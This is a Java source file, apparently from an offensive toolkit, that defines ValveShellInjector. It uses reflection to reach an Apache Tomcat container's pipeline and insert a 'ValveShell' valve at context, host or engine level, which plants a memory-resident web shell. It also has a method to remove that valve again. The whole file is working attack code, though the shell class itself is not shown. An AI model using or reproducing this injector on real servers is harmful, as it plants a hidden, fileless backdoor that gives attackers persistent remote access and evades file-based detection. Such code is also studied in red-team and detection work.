package org.sample.valve;

import org.sample.utils.Reflections;

public class ValveShellInjector {

    public enum Level { CONTEXT, HOST, ENGINE }

    private final Object container;
    private final Level level;

    public ValveShellInjector(Object standardContext) {
        this.container = standardContext;
        this.level = Level.CONTEXT;
    }

    public ValveShellInjector(Object container, Level level) {
        this.container = container;
        this.level = level;
    }

    public boolean inject() throws Exception {
        Object pipeline = Reflections.invokeMethod(container, "getPipeline",
                new Class<?>[]{});

        org.apache.catalina.Valve[] valves;
        try {
            valves = (org.apache.catalina.Valve[])
                    Reflections.invokeMethod(pipeline, "getValves", new Class<?>[]{});
        } catch (Exception e) {
            valves = new org.apache.catalina.Valve[0];
        }

        for (org.apache.catalina.Valve v : valves) {
            if (v instanceof ValveShell) {
                return false;
            }
        }

        ValveShell shellValve = new ValveShell();
        Reflections.invokeMethod(pipeline, "addValve",
                new Class<?>[]{org.apache.catalina.Valve.class}, shellValve);

        return true;
    }

    public void remove() throws Exception {
        Object pipeline = Reflections.invokeMethod(container, "getPipeline",
                new Class<?>[]{});
        org.apache.catalina.Valve[] valves = (org.apache.catalina.Valve[])
                Reflections.invokeMethod(pipeline, "getValves", new Class<?>[]{});

        for (org.apache.catalina.Valve v : valves) {
            if (v instanceof ValveShell) {
                Reflections.invokeMethod(pipeline, "removeValve",
                        new Class<?>[]{org.apache.catalina.Valve.class}, v);
                return;
            }
        }
    }

    public static ValveShellInjector atHostLevel(Object standardContext) throws Exception {
        Object host = Reflections.invokeMethod(standardContext, "getParent",
                new Class<?>[]{});
        return new ValveShellInjector(host, Level.HOST);
    }

    public static ValveShellInjector atEngineLevel(Object standardContext) throws Exception {
        Object host = Reflections.invokeMethod(standardContext, "getParent",
                new Class<?>[]{});
        Object engine = Reflections.invokeMethod(host, "getParent",
                new Class<?>[]{});
        return new ValveShellInjector(engine, Level.ENGINE);
    }
}
